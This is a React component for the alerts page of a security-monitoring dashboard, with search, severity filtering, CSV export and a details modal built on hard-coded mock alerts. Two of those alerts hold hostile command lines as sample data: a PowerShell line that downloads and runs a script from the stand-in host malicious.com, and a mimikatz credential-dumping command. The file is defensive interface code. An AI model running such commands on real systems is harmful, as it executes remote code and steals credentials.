import React, { useState, useEffect } from 'react'
import { Search, Filter, Download, Eye } from 'lucide-react'

const AlertsPage = () => {
  const [alerts, setAlerts] = useState([])
  const [filteredAlerts, setFilteredAlerts] = useState([])
  const [searchTerm, setSearchTerm] = useState('')
  const [severityFilter, setSeverityFilter] = useState('all')
  const [selectedAlert, setSelectedAlert] = useState(null)

  useEffect(() => {
    // Mock alerts data
    const mockAlerts = [
      {
        id: 1,
        timestamp: '2024-01-20T14:22:00Z',
        ruleName: 'PowerShell Remote File Download',
        severity: 'High',
        sourceHost: 'WORKSTATION-01',
        sourceIp: '192.168.1.105',
        processName: 'powershell.exe',
        aptStage: 'Execution',
        description: 'Detected PowerShell downloading file from external source',
        details: {
          commandLine: 'powershell.exe -ExecutionPolicy Bypass -Command "IEX (New-Object Net.WebClient).DownloadString(\'http://malicious.com/payload.ps1\')"',
          parentProcess: 'explorer.exe',
          userId: 'DOMAIN\\user01'
        }
      },
      {
        id: 2,
        timestamp: '2024-01-20T13:45:00Z',
        ruleName: 'Credential Dumping via Mimikatz',
        severity: 'Critical',
        sourceHost: 'DC-01',
        sourceIp: '192.168.1.10',
        processName: 'lsass.exe',
        aptStage: 'Credential Access',
        description: 'Potential credential dumping detected on domain controller',
        details: {
          commandLine: 'mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords"',
          parentProcess: 'cmd.exe',
          userId: 'DOMAIN\\admin'
        }
      },
      {
        id: 3,
        timestamp: '2024-01-20T12:30:00Z',
        ruleName: 'Suspicious Network Connection',
        severity: 'Medium',
        sourceHost: 'WORKSTATION-02',
        sourceIp: '192.168.1.106',
        processName: 'svchost.exe',
        aptStage: 'Command & Control',
        description: 'Unusual outbound connection to suspicious domain',
        details: {
          destinationIp: '185.220.101.45',
          destinationPort: '443',
          protocol: 'HTTPS'
        }
      }
    ]
    setAlerts(mockAlerts)
    setFilteredAlerts(mockAlerts)
  }, [])

  useEffect(() => {
    let filtered = alerts

    if (searchTerm) {
      filtered = filtered.filter(alert =>
        alert.ruleName.toLowerCase().includes(searchTerm.toLowerCase()) ||
        alert.sourceHost.toLowerCase().includes(searchTerm.toLowerCase()) ||
        alert.description.toLowerCase().includes(searchTerm.toLowerCase())
      )
    }

    if (severityFilter !== 'all') {
      filtered = filtered.filter(alert =>
        alert.severity.toLowerCase() === severityFilter.toLowerCase()
      )
    }

    setFilteredAlerts(filtered)
  }, [alerts, searchTerm, severityFilter])

  const getSeverityBadgeClass = (severity) => {
    switch (severity.toLowerCase()) {
      case 'critical': return 'badge-critical'
      case 'high': return 'badge-high'
      case 'medium': return 'badge-medium'
      case 'low': return 'badge-low'
      default: return 'badge-medium'
    }
  }

  const handleViewDetails = (alert) => {
    setSelectedAlert(alert)
  }

  const handleExportAlerts = () => {
    const csvContent = [
      ['Timestamp', 'Rule Name', 'Severity', 'Source Host', 'APT Stage', 'Description'],
      ...filteredAlerts.map(alert => [
        alert.timestamp,
        alert.ruleName,
        alert.severity,
        alert.sourceHost,
        alert.aptStage,
        alert.description
      ])
    ].map(row => row.join(',')).join('\n')

    const blob = new Blob([csvContent], { type: 'text/csv' })
    const url = window.URL.createObjectURL(blob)
    const a = document.createElement('a')
    a.href = url
    a.download = 'apt-alerts.csv'
    a.click()
    window.URL.revokeObjectURL(url)
  }

  return (
    <div>
      <div style={{ marginBottom: '32px' }}>
        <h1 style={{ fontSize: '32px', fontWeight: 'bold', marginBottom: '8px' }}>
          Security Alerts
        </h1>
        <p style={{ color: '#64748b' }}>
          Monitor and investigate threat detection alerts
        </p>
      </div>

      {/* Filters and Search */}
      <div className="card" style={{ marginBottom: '24px' }}>
        <div style={{ 
          display: 'flex', 
          gap: '16px', 
          alignItems: 'center',
          flexWrap: 'wrap'
        }}>
          <div style={{ flex: 1, minWidth: '200px' }}>
            <div style={{ position: 'relative' }}>
              <Search 
                size={18} 
                style={{ 
                  position: 'absolute', 
                  left: '12px', 
                  top: '50%', 
                  transform: 'translateY(-50%)',
                  color: '#6b7280'
                }} 
              />
              <input
                type="text"
                placeholder="Search alerts..."
                className="form-input"
                style={{ paddingLeft: '40px' }}
                value={searchTerm}
                onChange={(e) => setSearchTerm(e.target.value)}
              />
            </div>
          </div>
          
          <div style={{ display: 'flex', alignItems: 'center', gap: '8px' }}>
            <Filter size={18} color="#6b7280" />
            <select
              className="form-select"
              value={severityFilter}
              onChange={(e) => setSeverityFilter(e.target.value)}
              style={{ minWidth: '120px' }}
            >
              <option value="all">All Severities</option>
              <option value="critical">Critical</option>
              <option value="high">High</option>
              <option value="medium">Medium</option>
              <option value="low">Low</option>
            </select>
          </div>

          <button className="btn btn-secondary" onClick={handleExportAlerts}>
            <Download size={18} />
            Export
          </button>
        </div>
      </div>

      {/* Alerts Table */}
      <div className="card">
        <div style={{ marginBottom: '20px' }}>
          <h2 style={{ fontSize: '20px', fontWeight: '600' }}>
            Recent Alerts ({filteredAlerts.length})
          </h2>
        </div>

        <div style={{ overflowX: 'auto' }}>
          <table className="table">
            <thead>
              <tr>
                <th>Timestamp</th>
                <th>Rule Name</th>
                <th>Severity</th>
                <th>Source Host</th>
                <th>APT Stage</th>
                <th>Description</th>
                <th>Actions</th>
              </tr>
            </thead>
            <tbody>
              {filteredAlerts.map((alert) => (
                <tr key={alert.id}>
                  <td style={{ fontSize: '12px' }}>
                    {new Date(alert.timestamp).toLocaleString()}
                  </td>
                  <td style={{ fontWeight: '500' }}>{alert.ruleName}</td>
                  <td>
                    <span className={`badge ${getSeverityBadgeClass(alert.severity)}`}>
                      {alert.severity}
                    </span>
                  </td>
                  <td>{alert.sourceHost}</td>
                  <td>{alert.aptStage}</td>
                  <td style={{ maxWidth: '300px' }}>
                    <div style={{ 
                      overflow: 'hidden', 
                      textOverflow: 'ellipsis',
                      whiteSpace: 'nowrap'
                    }}>
                      {alert.description}
                    </div>
                  </td>
                  <td>
                    <button
                      className="btn btn-secondary"
                      onClick={() => handleViewDetails(alert)}
                      style={{ padding: '4px 8px' }}
                    >
                      <Eye size={14} />
                    </button>
                  </td>
                </tr>
              ))}
            </tbody>
          </table>
        </div>
      </div>

      {/* Alert Details Modal */}
      {selectedAlert && (
        <div className="modal-overlay" onClick={() => setSelectedAlert(null)}>
          <div className="modal" onClick={(e) => e.stopPropagation()}>
            <div className="modal-header">
              <h3 className="modal-title">Alert Details</h3>
              <button 
                className="close-btn"
                onClick={() => setSelectedAlert(null)}
              >
                ×
              </button>
            </div>
            
            <div>
              <div style={{ marginBottom: '20px' }}>
                <h4 style={{ fontWeight: '600', marginBottom: '8px' }}>Basic Information</h4>
                <div style={{ display: 'grid', gridTemplateColumns: '1fr 1fr', gap: '12px' }}>
                  <div>
                    <strong>Rule Name:</strong> {selectedAlert.ruleName}
                  </div>
                  <div>
                    <strong>Severity:</strong> 
                    <span className={`badge ${getSeverityBadgeClass(selectedAlert.severity)}`} style={{ marginLeft: '8px' }}>
                      {selectedAlert.severity}
                    </span>
                  </div>
                  <div>
                    <strong>Timestamp:</strong> {new Date(selectedAlert.timestamp).toLocaleString()}
                  </div>
                  <div>
                    <strong>APT Stage:</strong> {selectedAlert.aptStage}
                  </div>
                  <div>
                    <strong>Source Host:</strong> {selectedAlert.sourceHost}
                  </div>
                  <div>
                    <strong>Source IP:</strong> {selectedAlert.sourceIp}
                  </div>
                </div>
              </div>

              <div style={{ marginBottom: '20px' }}>
                <h4 style={{ fontWeight: '600', marginBottom: '8px' }}>Description</h4>
                <p>{selectedAlert.description}</p>
              </div>

              <div>
                <h4 style={{ fontWeight: '600', marginBottom: '8px' }}>Technical Details</h4>
                <div style={{ 
                  backgroundColor: '#f8fafc', 
                  padding: '12px', 
                  borderRadius: '6px',
                  fontSize: '12px',
                  fontFamily: 'monospace'
                }}>
                  {Object.entries(selectedAlert.details).map(([key, value]) => (
                    <div key={key} style={{ marginBottom: '4px' }}>
                      <strong>{key}:</strong> {value}
                    </div>
                  ))}
                </div>
              </div>
            </div>
          </div>
        </div>
      )}
    </div>
  )
}

export default AlertsPage
